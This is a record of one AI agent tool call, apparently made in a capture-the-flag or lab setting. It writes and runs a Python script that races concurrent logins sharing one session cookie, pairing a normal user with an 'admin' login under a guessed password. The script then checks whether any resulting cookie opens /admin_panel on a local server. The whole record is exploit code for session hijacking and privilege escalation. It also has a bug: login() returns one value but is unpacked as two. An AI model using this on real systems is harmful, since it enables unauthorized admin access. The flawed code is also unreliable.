# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"同 cookie 双登录竞态第二轮","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/dual.py \u003c\u003c'EOF'\nimport socket, threading, re, sys\n\ndef recv_all(s, wait=1.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ndef login(u, p, cookie=None):\n    body = f\"username={u}\u0026password={p}\"\n    h = f\"POST /login HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\n\"\n    if cookie: h += f\"Cookie: session={cookie}\\r\\n\"\n    h += f\"Content-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\"\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(h.encode())\n    d = recv_all(s)\n    s.close()\n    m = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", d)\n    return (m.group(1).decode() if m else None)\n\ndef admin_check(cookie):\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=5)\n    s.sendall(f\"GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={cookie}\\r\\n\\r\\n\".encode())\n    d = recv_all(s, 0.8)\n    s.close()\n    return b\"errorModal\" not in d and len(d.split(b\"\\r\\n\\r\\n\",1)[-1]) \u003e 4000\n\n_, r = login(\"test\", \"xpw1\")\nbase = re.search(rb\"Set-Cookie: session=([^;\\r\\n]+)\", r).group(1).decode()\nhits = 0\nfor rnd in range(8):\n    results = {}\n    barrier = threading.Barrier(2)\n    def run(key, u, p):\n        barrier.wait()\n        results[key] = login(u, p, cookie=base)\n    ts = [threading.Thread(target=run, args=(\"t\",\"test\",\"test\")), threading.Thread(target=run, args=(\"a\",\"admin\",\"xpw9\"))]\n    for t in ts: t.start()\n    for t in ts: t.join(3)\n    for k, ck in results.items():\n        if ck and admin_check(ck):\n            print(f\"round {rnd}: HIT cookie from {k}: {ck}\")\n            hits += 1\n    if admin_check(base):\n        print(f\"round {rnd}: HIT base\")\n        hits += 1\n    else:\n        base = results.get(\"t\") or base\nprint(\"total hits:\", hits)\nEOF\npython3 /tmp/dual.py"},"identifier":"dual_login_race_v2"}
```

